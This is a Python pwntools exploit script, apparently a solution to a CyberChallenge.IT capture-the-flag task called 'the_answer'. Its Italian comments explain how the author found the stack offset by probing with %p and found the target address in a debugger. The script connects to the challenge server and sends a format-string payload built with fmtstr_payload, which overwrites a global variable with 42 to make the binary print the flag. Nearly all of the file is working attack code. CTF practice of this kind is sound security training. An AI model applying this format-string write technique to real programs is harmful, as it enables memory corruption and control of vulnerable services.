#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# This exploit template was generated via:
# $ pwn template the_answer
from pwn import *

# Set up pwntools for the correct architecture
exe = context.binary = ELF(args.EXE or 'the_answer')

# Many built-in settings can be controlled on the command-line and show up
# in "args".  For example, to dump all data sent/received, and disable ASLR
# for all created processes...
# ./exploit.py DEBUG NOASLR



def start(argv=[], *a, **kw):
    '''Start the exploit against the target.'''
    if args.GDB:
        return gdb.debug([exe.path] + argv, gdbscript=gdbscript, *a, **kw)
    else:
        return process([exe.path] + argv, *a, **kw)

# Specify your GDB script here for debugging
# GDB will be launched if the exploit is run via e.g.
# ./exploit.py GDB
gdbscript = '''
tbreak main
continue
'''.format(**locals())

#===========================================================
#                    EXPLOIT GOES HERE
#===========================================================
# Arch:     amd64-64-little
# RELRO:      Partial RELRO
# Stack:      Canary found
# NX:         NX enabled
# PIE:        No PIE (0x400000)
# Stripped:   No

io = remote("answer.challs.cyberchallenge.it", 9122)


answer_addr = 0x601078

# payload = flat(
#     '%38x',     # Voglio scrivere 42 nell'answer (vengono scritti 3 caratteri daò programma inizialmente)
#     '%12$n',    # Ho scoperto che il mio programma mette il mio input nella decima posizione nello stack, quindi voglio scrivere li
#     'AAAAAAA',  # Lo stack deve essere allineato a 16 bit, quindi aggiungo 7 A per arrivare a 16 cose stampate e sopra metto 12 al posto di 10 perchè si è spostato
#     answer
# )


# Scoperto scrivendo AAAA..  e tanti %p %p che mi legge un argomento alla volta nello stack, quando vedrò le mie A (0x414141...) allora conto l'offset
offset = 10


'''
Io scopro che il mio argomento quando uso il programma finisce nella decima posizione dello stack
, voglio scrivere 42 nell'indirizzo della variabile "answer" per farmi stampare la flag (indirizzo scoperto nel debugger con "p &answer").
'''
payload = fmtstr_payload(offset, {answer_addr:42})

io.sendlineafter(b"your name?\n", payload)

print(io.recvline())



io.interactive()

